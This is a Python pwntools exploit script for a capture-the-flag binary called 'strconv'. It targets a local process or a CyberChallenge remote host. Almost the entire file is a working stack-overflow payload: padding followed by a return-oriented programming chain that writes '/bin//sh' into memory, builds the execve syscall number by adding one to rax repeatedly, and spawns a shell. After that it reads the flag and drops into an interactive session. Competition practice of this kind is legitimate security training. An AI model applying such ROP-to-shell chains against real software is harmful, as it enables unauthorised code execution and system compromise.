#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template strconv
from pwn import *
import struct

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'strconv')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("strconv.challs.cyberchallenge.it",37000)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No


p = b'\x00' + b'A' * 263

p += p64(0x000000000040a58e) # pop rsi ; ret
p += p64(0x00000000004e6000) # @ .data
p += p64(0x0000000000450e67) # pop rax ; ret
p += b'/bin//sh'
p += p64(0x00000000004533c5) # mov qword ptr [rsi], rax ; ret
p += p64(0x000000000040a58e) # pop rsi ; ret
p += p64(0x00000000004e6008) # @ .data + 8
p += p64(0x0000000000445bb0) # xor rax, rax ; ret
p += p64(0x00000000004533c5) # mov qword ptr [rsi], rax ; ret
p += p64(0x000000000040249f) # pop rdi ; ret
p += p64(0x00000000004e6000) # @ .data
p += p64(0x000000000040a58e) # pop rsi ; ret
p += p64(0x00000000004e6008) # @ .data + 8
p += p64(0x000000000049d4eb) # pop rdx ; pop rbx ; ret
p += p64(0x00000000004e6008) # @ .data + 8
p += p64(0x4141414141414141) # padding
p += p64(0x0000000000445bb0) # xor rax, rax ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x000000000048f630) # add rax, 1 ; ret
p += p64(0x0000000000402254) # syscall

##############################################
io = start()

print(io.recvuntil(b"> ").decode())

io.sendline(b"1")


print(io.recvuntil(b"Input : ").decode())

io.sendline(p)

io.sendline(b"0")

io.sendline(b"cat ./flag")

print(io.recvline().decode())

io.interactive()



